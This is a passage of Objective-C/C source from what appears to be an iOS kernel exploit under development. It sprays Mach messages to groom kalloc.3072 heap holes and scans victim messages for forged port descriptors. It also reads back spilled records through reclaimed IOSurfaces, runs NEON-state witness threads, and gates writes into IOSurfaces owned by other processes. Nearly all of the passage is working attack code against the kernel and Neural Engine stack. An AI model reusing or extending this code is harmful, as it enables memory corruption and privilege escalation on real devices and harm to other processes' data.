    pair_t *pairs = calloc(PAIR_COUNT, sizeof(*pairs));
    if (!drain || !pairs) {
        free(drain);
        free(pairs);
        return NULL;
    }

    int drainOK = 0;
    for (uint32_t i = 0; i < DRAIN_COUNT; i++) {
        drain[i] = make_port();
        if (drain[i]) {
            send_msg(drain[i], i, 2);
            drainOK++;
        }
    }
    [out appendFormat:@"  drain: %d/%u kmsgs queued (late-window sensors)\n", drainOK, DRAIN_COUNT];

    int pairOK = 0, portKind = 0;
    for (uint32_t i = 0; i < PAIR_COUNT; i++) {
        pairs[i].hole = make_port();
        pairs[i].victim = make_port();
        pairs[i].kind = (i >= (PAIR_COUNT - TAIL_PORTK_COUNT) ||
                         (i % PORT_VICTIM_EVERY == 3)) ? 1 : 0;
        /* v49: TAIL port-kind victims = 8-desc probe (descs 3..8 in tile);
           non-tail port-kind = 2-desc control. Inline/hole pairs unused. */
        pairs[i].descN = (pairs[i].kind == 1 &&
                          i >= (PAIR_COUNT - TAIL_PORTK_COUNT)) ? P044_PORT_DESC_N : 2;
        pairs[i].done = 0;
        if (pairs[i].hole && pairs[i].victim) {
            send_msg(pairs[i].hole, i, 0);
            if (pairs[i].kind == 1) {
                send_port_msg(pairs[i].victim, i, pairs[i].descN);
                    portKind++;
            } else {
                send_msg(pairs[i].victim, i, 1);
            }
            pairOK++;
        }
    }
    [out appendFormat:@"  spray: %d/%u pairs (inline=%d portkind=%d)\n",
        pairOK, PAIR_COUNT, pairOK - portKind, portKind];

    #if P044_HOLE_MODE == 2
    [out appendString:@"  HOLE_MODE=2: freeing contiguous RUN of hole+victim pairs [1024..1536) — adjacent frees so the request element's neighbor is a hole...\n"];
    for (uint32_t i = P044_HOLE_RUN_LO; i < P044_HOLE_RUN_HI; i++) {
        if (pairs[i].hole) recv_msg(pairs[i].hole, NULL, RECV_WAIT_MS_WORK);
        if (pairs[i].victim) {
            recv_msg(pairs[i].victim, NULL, RECV_WAIT_MS_WORK);
            pairs[i].done = 1; /* freed at fire time; not scanned */
        }
    }
    [out appendString:@"  Run freed (512 pairs = ~1024 adjacent 3072 elements).\n"];
#elif P044_HOLE_MODE == 1
    [out appendString:@"  Freeing holes to create empty kalloc.3072 slots (HOLE_MODE=1: freed-hole lane)...\n"];
    for (uint32_t i = 0; i < PAIR_COUNT; i++) {
        if (pairs[i].hole) recv_msg(pairs[i].hole, NULL, RECV_WAIT_MS_WORK);
    }
#else
    [out appendString:@"  HOLE_MODE=0: holes stay LIVE (kmsg-landing lane — neighbor is a live kmsg)\n"];
#endif
    sync();

#if P044_HOLE_MODE == 1
    [out appendString:@"  Spray complete. Holes freed (HOLE_MODE=1).\n"];
#elif P044_HOLE_MODE == 2
    [out appendString:@"  Spray complete. Contiguous-run holes freed (HOLE_MODE=2).\n"];
#else
    [out appendString:@"  Spray complete. HOLE_MODE=0 live-kmsg (holes NOT recv'd).\n"];
#endif
    *outDrain = drain;
    return pairs;
}

/* t+0 victim scan. Inline: success+diff, plus size-deviation rejections.
   Port-kind: BOTH success-with-diff AND non-timeout kernel rejection. */
+ (int)scanVictims:(pair_t *)pairs out:(NSMutableString *)out {
    uint8_t expected[PAYLOAD_SIZE];
    uint8_t actual[PAYLOAD_SIZE];
    int hits = 0;

    for (uint32_t i = 0; i < PAIR_COUNT; i++) {
        if (!pairs[i].victim || pairs[i].done) continue;

        uint32_t corruptSize = 0;
        kern_return_t kr = recv_msg_sz(pairs[i].victim, actual, RECV_WAIT_MS_WORK, &corruptSize,
                                       (pairs[i].kind == 0) ? P044_EXPECT_INLINE : P044_EXPECT_PORTK);

        if (pairs[i].kind == 0) {
            if (kr == MACH_MSG_SUCCESS) {
                pairs[i].done = 1;
                fill_payload(expected, i, 1);
                size_t first = SIZE_MAX;
                size_t changed = 0;
                for (size_t j = 0; j < PAYLOAD_SIZE; j++) {
                    if (actual[j] != expected[j]) {
                        if (first == SIZE_MAX) first = j;
                        changed++;
                    }
                }
                if (first != SIZE_MAX) {
                    hits++;
                    [out appendFormat:@"  HIT inline victim=%u first_diff=0x%zx changed=%zu\n",
                        i, first, changed];
                    hexdump16(actual, first, out);
                    kptr_scan(actual, (uint32_t)i, out);
                    fingerprint_scan(actual, first, out);
                    out_entry_scan(actual, out);
                }
            } else if (kr != MACH_RCV_TIMED_OUT && kr != MACH_RCV_INVALID_NAME) {
                pairs[i].done = 1;
                hits++;
                [out appendFormat:
                    @"  *** INLINE-REJECTION victim=%u recv kr=0x%x corrupt_msgh_size=0x%x (expected 0x%x) ***\n",
                    i, kr, corruptSize,
                    (unsigned)(sizeof(mach_msg_header_t) + PAYLOAD_SIZE)];
                ev_push(4, i, kr, NULL, corruptSize);
            }
        } else {
            /* D2 PORT-KIND PAYLOAD DIFF: control (2 descs) clean = body word 2
               and pad all zero. probe (8 descs) clean = body word 8, descs
               3..8 at body+0x1c..0x64 NONZERO (names + disp 0x11), pad from
               0x64 zero. Pad smash with ANE records + body intact = occupancy.
               Conversion needs forged nDesc/type or a non-fill kptr. */
            if (kr == MACH_MSG_SUCCESS) {
                uint32_t body = 0;
                memcpy(&body, actual, sizeof(body));
                int probe = (body == P044_PORT_DESC_N);
                int diff = (body != 2u && body != (uint32_t)P044_PORT_DESC_N);
                size_t padStart = probe ? (0x04 + 12 * P044_PORT_DESC_N) : 0x1c;
                size_t padEnd = (size_t)(sizeof(port_msg_t) - sizeof(mach_msg_header_t));
                for (size_t j = padStart; !diff && j < padEnd; j++) {
                    if (actual[j] != 0) diff = 1;
                }
                if (diff) {
                    pairs[i].done = 1;
                    hits++;
                    if (body != 2u && body != (uint32_t)P044_PORT_DESC_N) g_cls_body_forged++;
                    /* mach_msg_port_descriptor_t type is the last byte of each 12-byte desc.
                       control descs sit at payload+0x4 and +0x10; type at +0x0f / +0x1b. */
                    if (!probe && (actual[0x0f] != 0 || actual[0x1b] != 0)) g_cls_desc_forged++;
                    if (probe && (actual[0x0f+12*2] != 0 || actual[0x0f+12*3] != 0)) g_cls_desc_forged++;
                    [out appendFormat:@"  HIT port-kind victim=%u (%s, payload diff, body=0x%x desc_type=%u/%u)\n",
                        i, probe ? "PROBE 8-desc" : "control 2-desc", body,
                        (unsigned)actual[0x0f], (unsigned)actual[0x1b]];
                    hexdump16(actual, 0, out);
                    kptr_scan(actual, (uint32_t)i, out);
                    fingerprint_scan(actual, probe ? (0x04 + 12 * P044_PORT_DESC_N) : 0x1c, out);
                    out_entry_scan(actual, out);
                    hexdump16(actual, 0x430, out); /* v50: raw tail - out entry @0x444 */
                    ev_push(5, i, kr, actual, 0);
                } else if (probe) {
                    [out appendString:@"  PROBE 8-desc victim clean (tile missed this element — reject path is where the forge shows)\n"];
                }
            } else if (kr != MACH_RCV_TIMED_OUT && kr != MACH_RCV_INVALID_NAME) {
                pairs[i].done = 1;
                hits++;
                g_cls_reject++;
                if (pairs[i].descN == P044_PORT_DESC_N) {
                    /* v49: probe victim rejected at copyout = the record grid
                       forged desc3..8 dispositions to 0x00 (record [1][1] pair
                       bytes land on disp offsets); kernel refused the copyout.
                       DESCRIPTOR-REGION FORGE on a live kmsg — kernel-visible. */
                    g_cls_desc_reject++;
                    [out appendFormat:
                        @"  *** DESC-TILE FORGE victim=%u recv kr=0x%x — PROBE 8-desc REJECTED at copyout: record bytes landed on desc3..8 (disps forged 0x11->0x00) ***\n",
                        i, kr];
                    [out appendFormat:@"      corrupt_msgh_size=0x%x (expected 0x%x)\n",
                        corruptSize, (unsigned)sizeof(port_msg_t)];
                    ev_push(6, i, kr, NULL, 0);
                } else {
                [out appendFormat:
                    @"  *** PORT-KIND SIGNAL victim=%u recv kr=0x%x — KERNEL REJECTED CORRUPTED DESCRIPTORS ***\n",
                    i, kr];
                [out appendFormat:@"      corrupt_msgh_size=0x%x (expected 0x%x)\n",
                    corruptSize, (unsigned)sizeof(port_msg_t)];
                [out appendString:@"      kernel rejected the kmsg. Occupancy smash, not copyout conversion.\n"];
                ev_push(1, i, kr, NULL, corruptSize);
                }
            }
            /* timed out = port empty = normal; leave for the watcher */
        }
    }
    return hits;
}

+ (int)startWitnesses:(NSMutableString *)out {
    int started = 0;
    memset(g_witness, 0, sizeof(g_witness));
    for (int k = 0; k < NEON_WITNESS_COUNT; k++) {
        neon_wit_t *w = &g_witness[k];
        for (int q = 0; q < 64; q++) {
            w->magic[q] = 0x4e45000000000000ULL | ((uint64_t)k << 32) | (uint64_t)q;
        }
        if (pthread_create(&w->th, NULL, neon_witness_worker, w) != 0) {
            w->th = 0;
            continue;
        }
        w->port = pthread_mach_thread_np(w->th);
        started++;
    }
    for (int spin = 0; spin < 500; spin++) {
        int allReady = 1;
        for (int k = 0; k < NEON_WITNESS_COUNT; k++) {
            if (g_witness[k].th && !g_witness[k].ready) {
                allReady = 0;
                break;
            }
        }
        if (allReady) break;
        usleep(1000);
    }
    [out appendFormat:@"  NEON witnesses armed: %d/%d  flavor=%d COUNT=%u sizeof=%zu\n",
        started, NEON_WITNESS_COUNT, ARM_NEON_STATE64,
        (unsigned)ARM_NEON_STATE64_COUNT, sizeof(arm_neon_state64_t)];
    return started;
}

+ (void)stopWitnesses {
    for (int k = 0; k < NEON_WITNESS_COUNT; k++)
        g_witness[k].quit = 1;
    for (int k = 0; k < NEON_WITNESS_COUNT; k++) {
        neon_wit_t *w = &g_witness[k];
        if (w->th) {
            pthread_join(w->th, NULL);
            w->th = 0;
        }
        if (w->port) {
            mach_port_deallocate(mach_task_self(), w->port);
            w->port = MACH_PORT_NULL;
        }
    }
}

+ (int)neon_scan:(NSMutableString *)out tag:(NSString *)tag {
    /* v81 THE COUNTER VERDICT (the self-sample readback — see the witness
       worker): iters = live cycles; diffs = restored-state corruptions.
       The dead suspend+get_state block below is now OPT-IN (the 1540
       MIG_BAD_ARGUMENTS READ FAILs on 23F77 — P062 v4's PHASE A owns the
       RPC diagnosis matrix). */
    {
        uint64_t it = 0, df = 0; int live = 0;
        for (int k = 0; k < NEON_WITNESS_COUNT; k++) {
            if (!g_witness[k].th) continue;
            live++;
            it += g_witness[k].iters;
            df += g_witness[k].diffs;
        }
        [out appendFormat:@"  [NEON-v81] %@: live=%d iters=%llu diffs=%llu — %@\n",
            tag, live, (unsigned long long)it, (unsigned long long)df,
            df ? @"CANARY HIT (a restored NEON state differs from canonical — the save-buffer write receipt)" :
                 @"clean (the channel works; no corruption this window)"];
        if (df) {
            for (int k = 0; k < NEON_WITNESS_COUNT; k++) {
                if (g_witness[k].diffs) {
                    [out appendFormat:@"  [NEON-v81] wid=%d diffs=%llu of %llu iters\n",
                        k, (unsigned long long)g_witness[k].diffs,
                        (unsigned long long)g_witness[k].iters];
                }
            }
        }
        if (df > 0) return (int)df;
        /* v82: a clean self-sample window falls through to the RPC scan
           when the family is alive (the 17). On 23F77 the probe returns 0
           and this is a no-op — the self-sample verdict above stands. */
    }
    if (p044_neon_rpc_alive()) {
    [out appendFormat:@"  [NEON-v82] the RPC family is ALIVE on this build "
                      @"(suspend+get_state kr=0) — the EXTERNAL witness scan "
                      @"runs (the 23F77 wall does not apply here)\n"];
    int mismatches = 0;
    int fingerprints = 0;
    int printed = 0;
    int portDrift = 0;
    int magicClobber = 0;
    int unstable = 0;
    int deadPort = 0;
    const int printCap = 32;
    for (int k = 0; k < NEON_WITNESS_COUNT; k++) {
        neon_wit_t *w = &g_witness[k];
        if (!w->th || !w->port) continue;

        /* CONTROL 1 - port identity. The stored port must still be the
           port of this pthread. If the pthread handle was reused (thread
           died / was terminated), the stale name samples a DIFFERENT
           thread - that is the wid=4 foreign-state class, not a kernel
           write. Skip instead of mis-attributing. */
        thread_act_t expect = (thread_act_t)pthread_mach_thread_np(w->th);
        if (expect != w->port) {
            portDrift++;
            [out appendFormat:@"  [NEON-CTRL] PORT DRIFT wid=%d stored=0x%x pthread=0x%x - skipped (stale name would sample a foreign thread)\n",
                k, (unsigned)w->port, (unsigned)expect];
            continue;
        }

        /* CONTROL 2 - baseline integrity. If w->magic was clobbered the
           comparison baseline is wrong and every qword looks like a hit
           while the kernel state is untouched. Only canonical magic
           counts as a baseline. */
        for (int q = 0; q < 64; q++) {
            uint64_t canonical = 0x4e45000000000000ULL | ((uint64_t)k << 32) | (uint64_t)q;
            if (w->magic[q] != canonical) {
                magicClobber++;
                [out appendFormat:@"  [NEON-CTRL] MAGIC CLOBBER wid=%d qword=%d magic=0x%016llx canonical=0x%016llx - baseline invalid, HITs suppressed\n",
                    k, q, (unsigned long long)w->magic[q], (unsigned long long)canonical];
                break;
            }
        }

        /* v75.1: resolve the port FRESH for every scan - a stored name can
           outlive its rights. CONTROL 1 above already proved expect is this
           pthread's port; use that and refresh w->port. */
        thread_act_t port = expect;
        w->port = port;

        /* 0 = ok; nonzero packs the failing kr (0x80000000 = suspend,
           0x40000000 = get_state). */
        int (^readNeon)(arm_neon_state64_t *, mach_msg_type_number_t *) =
            ^int(arm_neon_state64_t *st, mach_msg_type_number_t *cntOut) {
                kern_return_t skr = thread_suspend(port);
                if (skr != KERN_SUCCESS) return (int)(0x80000000u | (skr & 0x7fffffffu));
                memset(st, 0, sizeof(*st));
                mach_msg_type_number_t cnt = ARM_NEON_STATE64_COUNT;
                kern_return_t gkr = thread_get_state(port, ARM_NEON_STATE64,
                                                     (thread_state_t)st, &cnt);
                thread_resume(port);
                if (cntOut) *cntOut = cnt;
                if (gkr != KERN_SUCCESS) return (int)(0x40000000u | (gkr & 0x3fffffffu));
                return 0;
            };

        arm_neon_state64_t st1;
        mach_msg_type_number_t cnt1 = 0;
        int kr1 = readNeon(&st1, &cnt1);
        if (kr1 != 0) {
            /* Diagnostic: does ANY flavor read on this port? */
            kern_return_t skr2 = thread_suspend(port);
            arm_thread_state64_t ts;
            mach_msg_type_number_t tcnt = ARM_THREAD_STATE64_COUNT;
            kern_return_t tkr = (skr2 == KERN_SUCCESS)
                ? thread_get_state(port, ARM_THREAD_STATE64,
                                   (thread_state_t)&ts, &tcnt)
                : skr2;
            if (skr2 == KERN_SUCCESS) thread_resume(port);
            deadPort++;
            [out appendFormat:@"  [NEON-CTRL] READ FAIL wid=%d port=0x%x kr=0x%x cnt=%u alt_kr=0x%x alt_cnt=%u\n",
                k, (unsigned)port, (unsigned)kr1, (unsigned)cnt1,
                (unsigned)tkr, (unsigned)tcnt];
            continue;
        }
        /* CONTROL 3 - second independent read: a transient read (suspend
           race / mid-context-switch) differs between the two; a real PCB
           change is stable. */
        arm_neon_state64_t st2;
        mach_msg_type_number_t cnt2 = 0;
        int kr2 = readNeon(&st2, &cnt2);
        BOOL have2 = (kr2 == 0);
        uint64_t *v1 = (uint64_t *)st1.__v;
        uint64_t *v2 = have2 ? (uint64_t *)st2.__v : NULL;
        BOOL sawMismatch = NO;
        BOOL sawUnstable = NO;

        for (int q = 0; q < 64; q++) {
            uint64_t cur = v1[q];
            uint64_t was = w->magic[q];
            uint64_t canonical = 0x4e45000000000000ULL | ((uint64_t)k << 32) | (uint64_t)q;
            if (was != canonical) continue;
            if (cur != was) {
                sawMismatch = YES;
                if (v2 && v2[q] != cur) sawUnstable = YES;
                mismatches++;
                if (printed < printCap) {
                    [out appendFormat:@"  *** NEON-WITNESS HIT wid=%d qword=%d val=0x%016llx (was 0x%016llx)%s ***\n",
                        k, q, (unsigned long long)cur, (unsigned long long)was,
                        (v2 && v2[q] == cur) ? " [stable x2]" : " [UNSTABLE]"];
                    printed++;
                }
            }
            uint32_t hi = (uint32_t)(cur >> 32);
            if (hi >= 0x000000c0u && hi <= 0x000000ffu) {
                fingerprints++;
                if (printed < printCap) {
                    [out appendFormat:@"  *** NEON-FINGERPRINT wid=%d qword=%d val=0x%016llx%s ***\n",
                        k, q, (unsigned long long)cur,
                        (v2 && v2[q] == cur) ? " [stable x2]" : " [UNSTABLE]"];
                    printed++;
                }
            }
            if (q + 1 < 64 &&
                hi >= 0x000000c0u && hi <= 0x000000ffu &&
                v1[q + 1] == 0x0000000100000001ULL &&
                !(v2 && v2[q] != cur)) {
                if (printed < printCap) {
                    [out appendFormat:@"  *** NEON-FILL-STRIDE wid=%d qword=%d val=0x%016llx nxt=0x%016llx (16B fill fingerprint)%s ***\n",
                        k, q, (unsigned long long)cur, (unsigned long long)v1[q + 1],
                        (v2 && v2[q] == cur && v2[q + 1] == v1[q + 1]) ? " [stable x2]" : " [UNSTABLE]"];
                    printed++;
                }
            }
        }
        if (sawMismatch && !have2) {
            [out appendFormat:@"  [NEON-CTRL] SINGLE READ ONLY wid=%d (second read failed; hit unconfirmed)\n", k];
        }
        if (sawUnstable) unstable++;
    }
    [out appendFormat:@"  NEON-WITNESS[%@]: baseline_mismatch=%d fingerprint=%d printed=%d/%d port_drift=%d magic_clobber=%d unstable=%d dead_port=%d\n",
        tag, mismatches, fingerprints, printed, printCap,
        portDrift, magicClobber, unstable, deadPort];
    return mismatches + fingerprints;
    }
    return 0;   /* clean self-sample window + a walled RPC family (23F77) */
}

+ (void)controlRecv:(pair_t *)pairs out:(NSMutableString *)out {
    (void)pairs;
    (void)out;
#if P044_CONTROL_RECV
    for (uint32_t i = (PAIR_COUNT / 2); i < PAIR_COUNT; i++) {
        if (pairs[i].victim && !pairs[i].done && pairs[i].kind == 1) {
            uint8_t actual[PAYLOAD_SIZE];
            uint32_t corruptSize = 0;
            kern_return_t kr = recv_msg_sz(pairs[i].victim, actual, RECV_WAIT_MS_CTRL,
                                           &corruptSize, P044_EXPECT_PORTK);
            if (kr == MACH_MSG_SUCCESS) {
                [out appendFormat:@"  CONTROL port-kind victim=%u kr=0x%x (SUCCESS; pre-fire port-kind recv is benign)\n",
                    i, kr];
            } else if (kr == MACH_RCV_TOO_LARGE) {
                [out appendFormat:@"  CONTROL port-kind victim=%u kr=0x%x (TOO_LARGE here is benign; corrupt_msgh_size=0x%x)\n",
                    i, kr, corruptSize];
            } else {
                [out appendFormat:@"  CONTROL port-kind victim=%u kr=0x%x (unexpected) corrupt_msgh_size=0x%x\n",
                    i, kr, corruptSize];
            }
            /* re-send so the pre-fire baseline does not consume the victim */
            send_port_msg(pairs[i].victim, i, pairs[i].descN);
                [out appendFormat:@"  CONTROL: re-queued port-kind victim=%u for fire\n", i];
            pairs[i].done = 0;
            return;
        }
    }
    [out appendString:@"  CONTROL: no mid-array port-kind victim found\n"];
#else
    (void)pairs;
    [out appendString:@"  CONTROL: disabled (P044_CONTROL_RECV=0)\n"];
#endif
}

/* v48 F4: post-fire reclaim read-back. Panic-B shape: the 62 spilled records
   persist in the freed kalloc.3072 element until zone reuse. Fresh 0xc00
   IOSurface allocations may reclaim that element; reading the raw base (no
   fill) shows any surviving [forge sid][0xcN][1][1] records. */
+ (int)reclaimReadbackOut:(NSMutableString *)out {
    if (!p044_sfCreate || !p044_sfBase || !p044_sfGetID || !p044_sfAllocSz) {
        [out appendString:@"  reclaim: surface syms unavailable\n"];
        return 0;
    }
    int hits = 0;
    for (uint32_t i = 0; i < P044_RECLAIM_SURF; i++) {
        CFTypeRef s = p044_surface_create(0xc00, out);
        if (!s) break;
        uint8_t *base = (uint8_t *)p044_sfBase(s);
        size_t n = p044_sfAllocSz(s);
        if (!base || !n) {
            P044_RELEASE(s);
            continue;
        }
        if (n > 0xc00) n = 0xc00;
        int saw = 0;
        for (size_t j = 0; j + 16 <= n; j += 4) {
            uint32_t sid = *(uint32_t *)&base[j];
            uint32_t sym = *(uint32_t *)&base[j + 4];
            if (sym >= 0xc0u && sym <= 0xffu &&
                *(uint32_t *)&base[j + 8] == 1u &&
                *(uint32_t *)&base[j + 12] == 1u) {
                int forged = 0;
                for (uint32_t k = 0; k < g_forgeCount; k++) {
                    if (g_forgeSids[k] == sid) { forged = 1; break; }
                }
                saw++;
                if (forged) {
                    g_cls_readback++;
                    g_cls_forge_sid++;
                    [out appendFormat:@"    *** RECLAIM FORGED-SID surf=%u @0x%zx sid=%u sym=0x%x (record read-back from the spilled hole) ***\n",
                        i, j, sid, sym];
                } else {
                    [out appendFormat:@"    *** RECLAIM RECORD surf=%u @0x%zx sid=%u sym=0x%x (foreign residue) ***\n",
                        i, j, sid, sym];
                }
            }
        }
        if (!saw && i == 0) {
            [out appendString:@"  reclaim[0]: no record residue in first 0xc00 surface (kernel may zero on alloc)\n"];
        }
        P044_RELEASE(s);
    }
    return hits + g_cls_readback;
}

#pragma mark - Model B (v47 E1: second live request / consumer)

+ (MLModel *)loadModelB:(NSMutableString *)out {
    NSBundle *bundle = [NSBundle mainBundle];
    NSURL *url = [bundle URLForResource:MODEL_B_NAME withExtension:@"mlmodelc"];
    if (!url) {
        NSURL *src = [bundle URLForResource:MODEL_B_NAME withExtension:@"mlmodel"];
        if (src) {
            NSError *cerr = nil;
            url = [MLModel compileModelAtURL:src error:&cerr];
            if (!url) {
                [out appendFormat:@"  STOP: B compile failed: %@\n", cerr.localizedDescription];
                return nil;
            }
        }
    }
    if (!url) {
        [out appendFormat:@"  STOP: model B '%@' not found in bundle\n", MODEL_B_NAME];
        return nil;
    }
    MLModelConfiguration *cfg = [[MLModelConfiguration alloc] init];
    cfg.computeUnits = MLComputeUnitsAll;
    NSError *err = nil;
    MLModel *m = [MLModel modelWithContentsOfURL:url configuration:cfg error:&err];
    if (!m) {
        [out appendFormat:@"  STOP: B load failed: %@\n", err.localizedDescription];
        return nil;
    }
    [out appendFormat:@"  B loaded: %@ (%@)\n", MODEL_B_NAME, url.lastPathComponent];
    return m;
}

+ (MLDictionaryFeatureProvider *)providerB:(NSMutableString *)out {
    NSMutableDictionary<NSString *, MLFeatureValue *> *features =
        [NSMutableDictionary dictionary];
    for (uint32_t i = 0; i < 127u; i++) {
        NSString *name = [NSString stringWithFormat:@"x_%03u", i];
        NSError *err = nil;
        MLMultiArray *array = [[MLMultiArray alloc] initWithShape:@[@1]
                                                       dataType:MLMultiArrayDataTypeDouble
                                                          error:&err];
        if (!array) {
            [out appendFormat:@"  STOP: B multiarray failed for %@: %@\n",
                name, err.localizedDescription];
            return nil;
        }
        /* v48 F3 B-sentinel fix: v47 used i+1 (1..127) — min model gives y=1
           always, insensitive to smashes. All-613 baseline: any spilled
           record sid (< 613) drops y -> sensitive consumer. */
        array[0] = @(613.0);
        features[name] = [MLFeatureValue featureValueWithMultiArray:array];
    }
    NSError *err = nil;
    MLDictionaryFeatureProvider *provider =
        [[MLDictionaryFeatureProvider alloc] initWithDictionary:features error:&err];
    if (!provider) {
        [out appendFormat:@"  STOP: B provider failed: %@\n", err.localizedDescription];
        return nil;
    }
    return provider;
}

/* One live B predict. Returns y (first output) or NAN on failure. */
+ (double)predictB:(MLModel *)m provider:(MLDictionaryFeatureProvider *)provider
               tag:(NSString *)tag out:(NSMutableString *)out {
    if (!m || !provider) return NAN;
    NSDate *t0 = [NSDate date];
    NSError *err = nil;
    id<MLFeatureProvider> pred = [m predictionFromFeatures:provider error:&err];
    double y = NAN;
    if (pred) {
        NSString *outName = [pred.featureNames anyObject];
        MLFeatureValue *v = outName ? [pred featureValueForName:outName] : nil;
        if (v && v.type == MLFeatureTypeMultiArray) {
            MLMultiArray *ma = v.multiArrayValue;
            y = ma.count ? [ma[0] doubleValue] : NAN;
        } else if (v && v.type == MLFeatureTypeDouble) {
            y = v.doubleValue;
        }
    }
    [out appendFormat:@"  B[%@] y=%s%.0f t=%.2fs err=%@\n",
        tag, isnan(y) ? "<" : "", isnan(y) ? 0.0 : y,
        -[t0 timeIntervalSinceNow],
        err ? err.localizedDescription : @"-"];
    return y;
}

/* ---- v78 attribution helpers ------------------------------------------- */
static p044_sf_u32_t p044_sfFmt, p044_sfW, p044_sfH, p044_sfBpr;
static NSString *p044_docs_dir(void) {
    return NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
}
static void p044_sf_resolve_v78(void) {
    if (!p044_sfFmt)  p044_sfFmt  = (p044_sf_u32_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetPixelFormat");
    if (!p044_sfW)    p044_sfW    = (p044_sf_u32_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetWidth");
    if (!p044_sfH)    p044_sfH    = (p044_sf_u32_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetHeight");
    if (!p044_sfBpr)  p044_sfBpr  = (p044_sf_u32_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetBytesPerRow");
}
static void p044_sid_desc_of(CFTypeRef f, p044_sid_desc *d) {
    memset(d, 0, sizeof *d);
    if (!f) return;
    d->live = 1;
    d->size = p044_sfAllocSz ? (uint32_t)p044_sfAllocSz(f) : 0;
    p044_sf_resolve_v78();
    d->fmt = p044_sfFmt ? p044_sfFmt(f) : 0;
    d->w   = p044_sfW   ? p044_sfW(f)   : 0;
    d->h   = p044_sfH   ? p044_sfH(f)   : 0;
    d->bpr = p044_sfBpr ? p044_sfBpr(f) : 0;
}
/* 0 = ours (staged by this probe, or the surface this install holds for the
   guest loop); 1 = not in the birth set, so it appeared after this process
   started (ours, or something reacting to us); 2 = present at process birth
   with an unchanged descriptor; 3 = id was in the birth set but the
   descriptor changed (recycled); -1 = no birth census. */
static int p044_sid_class(uint32_t sid, CFTypeRef f) {
    for (uint32_t k = 0; k < g_nSurf; k++)
        if (g_surfSids[k] && g_surfSids[k] == sid) return 0;
    if (g_guestHold && ((g_guestHoldSid && g_guestHoldSid == sid) || CFEqual(g_guestHold, f)))
        return 0;
    if (!g_birthDone) return -1;
    if (sid <= P044_SID_MAX && g_birth[sid].live) {
        p044_sid_desc d; p044_sid_desc_of(f, &d);
        return (d.size == g_birth[sid].size && d.fmt == g_birth[sid].fmt &&
                d.w == g_birth[sid].w && d.h == g_birth[sid].h &&
                d.bpr == g_birth[sid].bpr) ? 2 : 3;
    }
    return 1;
}
static NSString *p044_cls_name(int c) {
    switch (c) {
        case 0:  return @"ours";
        case 1:  return @"after-birth";
        case 2:  return @"pre-existing";
        case 3:  return @"recycled-id";
        default: return @"no-birth-census";
    }
}
/* v78 FOREIGN TARGET GATE. Returns 0 (and a reason) unless the target is
   either guest-proven (the magic tile) or foreign by every test we can run
   from userland. A zeroed, unmapped surface is rejected even if it might be
   foreign: it cannot be told from a fresh surface of our own. */
static int p044_target_gate(uint32_t sid, CFTypeRef f, NSString **why) {
    if (why) *why = nil;
    if (!f) { if (why) *why = @"does not resolve from this task"; return 0; }
    uint32_t rt = p044_sfGetID ? p044_sfGetID(f) : sid;
    if (rt != sid) {
        if (why) *why = [NSString stringWithFormat:@"round-trip broken (GetID=%u)", rt];
        return 0;
    }
    size_t sz = p044_sfAllocSz ? p044_sfAllocSz(f) : 0;
    if (sz != P044_REQ_OUT_BYTES) {
        if (why) *why = [NSString stringWithFormat:@"size %zu is not the 0x4000 the output needs", sz];
        return 0;
    }
    int cls = p044_sid_class(sid, f);
    if (cls == 0) { if (why) *why = @"one of our own surfaces"; return 0; }
    uint8_t head[64] = {0};
    int got = 0;
    if (p044_sfLock(f, 1, NULL) == 0) {
        uint8_t *b = (uint8_t *)p044_sfBase(f);
        if (b) { memcpy(head, b, sizeof head); got = 1; }
        p044_sfUnlock(f, 1, NULL);
    }
    if (got) {
        int magic = 1;
        for (int i = 0; i < 64; i++) if (head[i] != ((i & 1) ? 0x4b : 0x1d)) { magic = 0; break; }
        if (magic) return 1;
    }
    if (cls != 2) {
        if (why) *why = [NSString stringWithFormat:@"class %@ — only a surface that existed before this process started is claimable as foreign",
                         p044_cls_name(cls)];
        return 0;
    }
    uint32_t uc = p044_sfUseCount ? p044_sfUseCount(f) : 0;
    if (uc < 1) {
        if (why) *why = @"useCount=0 (nobody has it mapped)";
        return 0;
    }
    if (!got) { if (why) *why = @"content unreadable"; return 0; }
    int nz = 0;
    for (int i = 0; i < 64; i++) if (head[i]) { nz = 1; break; }
    if (!nz) { if (why) *why = @"content is all zero"; return 0; }
    return 2;
}
/* v78: one path for every target, file override and census pick alike:
   gate, then byte-stable across a 1.2 s read-only re-diff, then the gate
   again (the id may be recycled inside the window). Read-only locks only. */
static void p044_check_target(uint32_t sid, BOOL fileTarget, NSMutableString *out) {
    CFTypeRef f = p044_sfLookup(sid);
    NSString *why = nil;
    int kind = 0;
    if (!f) {
        [out appendFormat:@"  [v78] %@ sid %u does not resolve from this task — not armed\n",
            fileTarget ? @"file target" : @"candidate", sid];
        return;
    }
    kind = p044_target_gate(sid, f, &why);
    if (!kind) {
        [out appendFormat:@"  [v78] %@ sid %u REJECTED: %@ — not armed on it\n",
            fileTarget ? @"file target" : @"candidate", sid, why];
        P044_RELEASE(f);
        return;
    }
    size_t sz = p044_sfAllocSz ? p044_sfAllocSz(f) : 0;
    uint32_t ucA = p044_sfUseCount ? p044_sfUseCount(f) : 0;
    uint8_t snapA[sizeof(g_foreignSnap)], snapB[sizeof(g_foreignSnap)];
    BOOL gotA = NO, gotB = NO;
    if (p044_sfLock(f, 1, NULL) == 0) {
        uint8_t *b = (uint8_t *)p044_sfBase(f);
        if (b) { memcpy(snapA, b, sizeof snapA); gotA = YES; }
        p044_sfUnlock(f, 1, NULL);
    }
    P044_RELEASE(f);
    if (!gotA) {
        [out appendFormat:@"  [v78] candidate sid=%u size=%zu: pre snapshot FAILED — skipped\n", sid, sz];
        return;
    }
    [NSThread sleepForTimeInterval:1.2];
    f = p044_sfLookup(sid);
    if (!f) {
        [out appendFormat:@"  [v78] candidate sid=%u died inside the stillness window — skipped\n", sid];
        return;
    }
    int kind2 = p044_target_gate(sid, f, &why);
    uint32_t ucB = p044_sfUseCount ? p044_sfUseCount(f) : 0;
    if (kind2 && p044_sfLock(f, 1, NULL) == 0) {
        uint8_t *b = (uint8_t *)p044_sfBase(f);
        if (b) { memcpy(snapB, b, sizeof snapB); gotB = YES; }
        p044_sfUnlock(f, 1, NULL);
    }
    P044_RELEASE(f);
    if (!kind2) {
